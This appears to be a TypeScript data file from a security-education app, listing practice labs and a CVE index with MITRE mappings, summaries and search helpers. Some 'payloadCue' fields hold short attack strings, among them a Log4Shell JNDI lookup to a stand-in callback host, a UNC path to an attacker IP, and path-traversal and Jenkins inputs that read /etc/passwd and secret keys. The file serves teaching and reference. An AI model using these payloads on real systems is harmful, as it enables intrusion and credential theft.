import { Book, CveEntry, PracticeLab } from '../types/library';

export const PRACTICE_LABS: PracticeLab[] = [
  {
    id: 'ps-sqli',
    title: 'SQL Injection & Auth Bypass',
    provider: 'PortSwigger',
    topics: ['Web security', 'Secure development', 'Security testing'],
    difficulty: 'Beginner',
    summary: 'Practice UNION attacks, blind time-based extraction, and parameterized query defenses.',
    url: 'https://portswigger.net/web-security/sql-injection',
  },
  {
    id: 'ps-oauth',
    title: 'OAuth 2.0 & API Authentication',
    provider: 'PortSwigger',
    topics: ['Web security', 'Cybersecurity', 'Privacy & risk'],
    difficulty: 'Intermediate',
    summary: 'Exploit flawed redirect_uri validation, missing state checks, and token leakage.',
    url: 'https://portswigger.net/web-security/oauth',
  },
  {
    id: 'ps-ssrf',
    title: 'Server-Side Request Forgery (SSRF)',
    provider: 'PortSwigger',
    topics: ['Web security', 'Cloud security'],
    difficulty: 'Intermediate',
    summary: 'Pivot from internal metadata endpoints to cloud instance credentials and internal admin APIs.',
    url: 'https://portswigger.net/web-security/ssrf',
  },
  {
    id: 'ps-graphql',
    title: 'GraphQL API Vulnerabilities',
    provider: 'PortSwigger',
    topics: ['Web security', 'Security testing'],
    difficulty: 'Intermediate',
    summary: 'Abuse introspection, batched queries, and authorization gaps in GraphQL schemas.',
    url: 'https://portswigger.net/web-security/graphql',
  },
  {
    id: 'thm-network',
    title: 'Network Services & Packet Analysis',
    provider: 'TryHackMe',
    topics: ['Network security', 'Security operations'],
    difficulty: 'Beginner',
    summary: 'Enumerate SMB, DNS, and HTTP flows with Nmap, Wireshark, and packet captures.',
    url: 'https://tryhackme.com/module/network-security',
  },
  {
    id: 'thm-soc',
    title: 'SOC Level 1 & Incident Response',
    provider: 'TryHackMe',
    topics: ['Security operations', 'Forensics'],
    difficulty: 'Intermediate',
    summary: 'Triage SIEM alerts, hunt malicious PowerShell logs, and reconstruct attacker timelines.',
    url: 'https://tryhackme.com/path/outline/soclevel1',
  },
  {
    id: 'htb-k8s',
    title: 'Container & Cloud Breakout Labs',
    provider: 'Hack The Box',
    topics: ['Cloud security', 'Systems'],
    difficulty: 'Advanced',
    summary: 'Audit misconfigured Kubernetes RBAC, Docker socket escapes, and IAM privilege paths.',
    url: 'https://academy.hackthebox.com/',
  },
  {
    id: 'ch-modern',
    title: 'Symmetric & Asymmetric Crypto Challenges',
    provider: 'CryptoHack',
    topics: ['Cryptography', 'Secure development'],
    difficulty: 'Intermediate',
    summary: 'Break padding oracles, weak RSA exponents, and nonce reuse in interactive Python labs.',
    url: 'https://cryptohack.org/challenges/',
  },
  {
    id: 'cd-memory',
    title: 'Volatility Memory Forensics Labs',
    provider: 'CyberDefenders',
    topics: ['Forensics', 'Systems', 'Security operations'],
    difficulty: 'Intermediate',
    summary: 'Investigate real RAM dumps to uncover injected processes, C2 beacons, and rootkits.',
    url: 'https://cyberdefenders.org/blueteam-ctf-challenges/',
  },
  {
    id: 'otw-bandit',
    title: 'Linux Privilege & Binary Wargames',
    provider: 'OverTheWire',
    topics: ['Systems', 'Security testing'],
    difficulty: 'Beginner',
    summary: 'Master shell survival, file permissions, SSH keys, and SUID escalation step by step.',
    url: 'https://overthewire.org/wargames/bandit/',
  },
];

export const CVE_INDEX: CveEntry[] = [
  {
    id: 'cve-2024-6387',
    cveId: 'CVE-2024-6387',
    title: 'regreSSHion OpenSSH Unauthenticated RCE',
    severity: 'Critical',
    cvss: 8.1,
    year: 2024,
    affectedProduct: 'OpenSSH sshd (glibc-based Linux)',
    mitreId: 'T1190',
    mitreTactic: 'Initial Access · Exploit Public-Facing Application',
    payloadCue: 'SIGALRM race condition in syslog() non-async-signal-safe handler before authentication',
    summary: 'Signal handler race condition in OpenSSH server enabling remote code execution as root without credentials on vulnerable builds.',
    topics: ['Systems', 'Network security', 'Security testing'],
    searchKeywords: ['openssh', 'ssh', 'race condition', 'linux', 'rce', 'sshd'],
  },
  {
    id: 'cve-2024-3094',
    cveId: 'CVE-2024-3094',
    title: 'XZ Utils Backdoor Supply-Chain Compromise',
    severity: 'Critical',
    cvss: 10.0,
    year: 2024,
    affectedProduct: 'xz / liblzma 5.6.0 – 5.6.1',
    mitreId: 'T1195.002',
    mitreTactic: 'Initial Access · Compromise Software Supply Chain',
    payloadCue: 'IFUNC RSA_public_decrypt hook injecting pre-auth Ed448-signed payload via sshd systemd link',
    summary: 'Malicious upstream maintainer planted obfuscated test artifacts that hijacked SSH authentication verification via liblzma.',
    topics: ['Systems', 'Secure development', 'Security operations'],
    searchKeywords: ['xz', 'supply chain', 'backdoor', 'liblzma', 'sshd', 'malware'],
  },
  {
    id: 'cve-2024-21762',
    cveId: 'CVE-2024-21762',
    title: 'Fortinet FortiOS SSL-VPN Out-of-Bounds Write',
    severity: 'Critical',
    cvss: 9.8,
    year: 2024,
    affectedProduct: 'FortiOS SSL-VPN Gateways',
    mitreId: 'T1190',
    mitreTactic: 'Initial Access · Perimeter Appliance RCE',
    payloadCue: 'Crafted HTTP chunked transfer-encoding lengths triggering heap overflow over TLS',
    summary: 'Unauthenticated remote attackers send crafted HTTP requests to SSL-VPN endpoints to overwrite memory and execute arbitrary code.',
    topics: ['Network security', 'Systems', 'Security operations'],
    searchKeywords: ['fortinet', 'fortios', 'vpn', 'network', 'overflow', 'firewall'],
  },
  {
    id: 'cve-2023-4966',
    cveId: 'CVE-2023-4966',
    title: 'Citrix Bleed NetScaler ADC Session Hijack',
    severity: 'Critical',
    cvss: 9.4,
    year: 2023,
    affectedProduct: 'Citrix NetScaler ADC & Gateway',
    mitreId: 'T1550.004',
    mitreTactic: 'Defense Evasion / Credential Access · Session Token Theft',
    payloadCue: 'Oversized HTTP Host header leaking uninitialized memory containing active NSC_AAAC cookies',
    summary: 'Buffer over-read exposes live session tokens in HTTP responses, letting attackers bypass MFA completely.',
    topics: ['Network security', 'Web security', 'Security operations'],
    searchKeywords: ['citrix', 'session', 'cookie', 'mfa bypass', 'netscaler', 'web'],
  },
  {
    id: 'cve-2023-34362',
    cveId: 'CVE-2023-34362',
    title: 'MOVEit Transfer Unauthenticated SQL Injection',
    severity: 'Critical',
    cvss: 9.8,
    year: 2023,
    affectedProduct: 'Progress MOVEit Transfer',
    mitreId: 'T1505.003',
    mitreTactic: 'Persistence · Web Shell via SQLi',
    payloadCue: 'moveitisapi.dll header injection chained into database token minting and human2.aspx drop',
    summary: 'SQL injection in file-transfer web API allows attackers to extract keys, forge admin sessions, and deploy web shells.',
    topics: ['Web security', 'Security testing', 'Forensics'],
    searchKeywords: ['sqli', 'sql injection', 'moveit', 'web shell', 'iis'],
  },
  {
    id: 'cve-2023-23397',
    cveId: 'CVE-2023-23397',
    title: 'Microsoft Outlook Zero-Click NTLM Relay Leak',
    severity: 'Critical',
    cvss: 9.8,
    year: 2023,
    affectedProduct: 'Microsoft Outlook for Windows',
    mitreId: 'T1187',
    mitreTactic: 'Credential Access · Forced Authentication',
    payloadCue: 'PidLidReminderFileParameter UNC path \\attacker-ip\\share\\sound.wav inside calendar invite',
    summary: 'Malicious reminder sound UNC path triggers outbound SMB NTLMv2 authentication the moment an invite arrives without clicking.',
    topics: ['Network security', 'Security operations', 'Cybersecurity'],
    searchKeywords: ['ntlm', 'smb', 'outlook', 'phishing', 'relay', 'zero-click'],
  },
  {
    id: 'cve-2022-22965',
    cveId: 'CVE-2022-22965',
    title: 'Spring4Shell ClassLoader Property Injection',
    severity: 'Critical',
    cvss: 9.8,
    year: 2022,
    affectedProduct: 'Spring Framework on JDK 9+ / Tomcat',
    mitreId: 'T1190',
    mitreTactic: 'Execution · Exploit Public-Facing Application',
    payloadCue: 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=<jsp payload>',
    summary: 'Data binding exposes nested Java ClassLoader properties, letting attackers reconfigure Tomcat access logs into writable JSP web shells.',
    topics: ['Web security', 'Secure development', 'Security testing'],
    searchKeywords: ['spring', 'java', 'classloader', 'tomcat', 'rce', 'web'],
  },
  {
    id: 'cve-2021-44228',
    cveId: 'CVE-2021-44228',
    title: 'Log4Shell Apache Log4j2 JNDI Lookup RCE',
    severity: 'Critical',
    cvss: 10.0,
    year: 2021,
    affectedProduct: 'Apache Log4j 2.0-beta9 to 2.14.1',
    mitreId: 'T1059',
    mitreTactic: 'Execution · Command & Scripting Interpreter',
    payloadCue: '${jndi:ldap://callback.example/a} inside User-Agent, X-Api-Version, or form input',
    summary: 'Message lookup substitution evaluates attacker-controlled JNDI LDAP/RMI URIs during routine log formatting.',
    topics: ['Web security', 'Secure development', 'Cloud security'],
    searchKeywords: ['log4j', 'jndi', 'ldap', 'java', 'rce', 'logging'],
  },
  {
    id: 'cve-2021-26855',
    cveId: 'CVE-2021-26855',
    title: 'ProxyLogon Exchange Server SSRF Chain',
    severity: 'Critical',
    cvss: 9.8,
    year: 2021,
    affectedProduct: 'Microsoft Exchange Server 2013–2019',
    mitreId: 'T1505.003',
    mitreTactic: 'Initial Access + Persistence · SSRF to Web Shell',
    payloadCue: 'Cookie: X-AnonResource=true; X-AnonResource-Backend=<target>/ecp/default.flt?~3',
    summary: 'Pre-auth SSRF bypasses Exchange frontend routing and pairs with arbitrary file write for full mail server compromise.',
    topics: ['Web security', 'Network security', 'Forensics'],
    searchKeywords: ['ssrf', 'exchange', 'proxylogon', 'web', 'forensics'],
  },
  {
    id: 'cve-2024-23897',
    cveId: 'CVE-2024-23897',
    title: 'Jenkins CLI Arbitrary File Read (@ Argument)',
    severity: 'Critical',
    cvss: 9.8,
    year: 2024,
    affectedProduct: 'Jenkins <= 2.441 / LTS <= 2.426.2',
    mitreId: 'T1552.001',
    mitreTactic: 'Credential Access · Unsecured Credentials in Files',
    payloadCue: 'args4j expandAtFiles(@/etc/passwd or @/var/jenkins_home/secrets/master.key)',
    summary: 'Built-in args4j command parser expands @filepath arguments by default, leaking cryptographic master keys and files.',
    topics: ['Cloud security', 'Web security', 'Secure development'],
    searchKeywords: ['jenkins', 'ci/cd', 'file read', 'cloud', 'secrets'],
  },
  {
    id: 'cve-2025-1974',
    cveId: 'CVE-2025-1974',
    title: 'IngressNightmare Kubernetes NGINX Controller RCE',
    severity: 'Critical',
    cvss: 9.8,
    year: 2025,
    affectedProduct: 'ingress-nginx controller < 1.12.1',
    mitreId: 'T1610',
    mitreTactic: 'Execution · Container & Cluster Compromise',
    payloadCue: 'AdmissionReview webhook injection + ssl_engine directive loading uploaded shared object via /proc/pid/fd',
    summary: 'Unauthenticated admission webhook validation injects arbitrary NGINX directives yielding cluster-wide secret access.',
    topics: ['Cloud security', 'Systems', 'Security testing'],
    searchKeywords: ['kubernetes', 'k8s', 'nginx', 'ingress', 'cloud', 'container'],
  },
  {
    id: 'cve-2019-11510',
    cveId: 'CVE-2019-11510',
    title: 'Pulse Connect Secure Arbitrary File Reading',
    severity: 'Critical',
    cvss: 10.0,
    year: 2019,
    affectedProduct: 'Pulse Connect Secure SSL VPN',
    mitreId: 'T1003',
    mitreTactic: 'Credential Access · Dump Cached Plaintext Tokens',
    payloadCue: '/dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd?/dana/html5acc/guacamole/',
    summary: 'Pre-auth directory traversal discloses system password hashes, active session cookies, and cached VPN credentials.',
    topics: ['Web security', 'Network security', 'Bug Bounty'],
    searchKeywords: ['traversal', 'path traversal', 'vpn', 'lfi', 'bug bounty'],
  },
];

export function getLabsForBook(book: Book, limit = 3): PracticeLab[] {
  const keys = new Set([book.category, ...(book.topics || [])]);
  const scored = PRACTICE_LABS.map((lab) => {
    let score = 0;
    for (const t of lab.topics) {
      if (keys.has(t)) score += 2;
      if (t === book.category) score += 2;
    }
    if (book.isBugBounty && lab.provider === 'PortSwigger') score += 3;
    if (lab.difficulty === book.difficulty) score += 1;
    return { lab, score };
  })
    .filter((entry) => entry.score > 0)
    .sort((a, b) => b.score - a.score);

  if (scored.length === 0) {
    return PRACTICE_LABS.slice(0, limit);
  }
  return scored.slice(0, limit).map((e) => e.lab);
}

export function filterCves(query: string, mitreFilter: string): CveEntry[] {
  const q = query.trim().toLowerCase();
  const m = mitreFilter.trim().toLowerCase();
  return CVE_INDEX.filter((item) => {
    if (m && !item.mitreId.toLowerCase().includes(m) && !item.mitreTactic.toLowerCase().includes(m)) {
      return false;
    }
    if (!q) return true;
    const hay = [
      item.cveId,
      item.title,
      item.affectedProduct,
      item.mitreId,
      item.mitreTactic,
      item.payloadCue,
      item.summary,
      ...item.topics,
      ...item.searchKeywords,
    ]
      .join(' ')
      .toLowerCase();
    return hay.includes(q);
  });
}

export function findRelatedBooksForCve(cve: CveEntry, books: Book[], limit = 3): Book[] {
  const topicSet = new Set(cve.topics);
  const scored: { book: Book; score: number }[] = [];
  for (const book of books) {
    let score = 0;
    if (topicSet.has(book.category)) score += 3;
    for (const t of book.topics) {
      if (topicSet.has(t)) score += 2;
    }
    const text = `${book.title} ${book.description}`.toLowerCase();
    for (const kw of cve.searchKeywords) {
      if (text.includes(kw)) score += 3;
    }
    if (book.access === 'Read here') score += 1;
    if (score >= 4) scored.push({ book, score });
  }
  return scored
    .sort((a, b) => b.score - a.score || b.book.year - a.book.year)
    .slice(0, limit)
    .map((x) => x.book);
}
